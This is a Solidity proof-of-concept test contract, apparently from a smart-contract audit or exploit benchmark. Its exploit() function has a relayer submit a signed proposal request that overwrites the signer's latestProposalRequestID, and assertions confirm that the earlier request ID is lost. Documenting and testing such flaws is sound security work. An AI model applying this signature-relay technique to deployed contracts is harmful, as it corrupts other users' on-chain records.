// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");

        bytes32 reqA = _submitWithSig(pk, signer, projectA, "recA", "urlA");
        bytes32 reqB = _submitWithSig(pk, relayer, projectB, "recB", "urlB");

        // The signer's latestProposalRequestID is overwritten by the second request
        assertEq(blueprint.getLatestProposalRequestID(signer), reqB, "signer slot not overwritten");
        assertTrue(reqA != reqB, "request IDs should differ");
        assertTrue(blueprint.getLatestProposalRequestID(signer) != reqA, "historical request A lost");

        // Relayer slot untouched
        assertEq(blueprint.getLatestProposalRequestID(relayer), bytes32(0), "relayer slot written");
    }

    function _submitWithSig(uint256 pk, address caller, bytes32 projectId, string memory rec, string memory url)
        private
        returns (bytes32)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(projectId, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(caller);
        return blueprint.createProjectIDAndProposalRequestWithSig(projectId, rec, url, sig);
    }
}
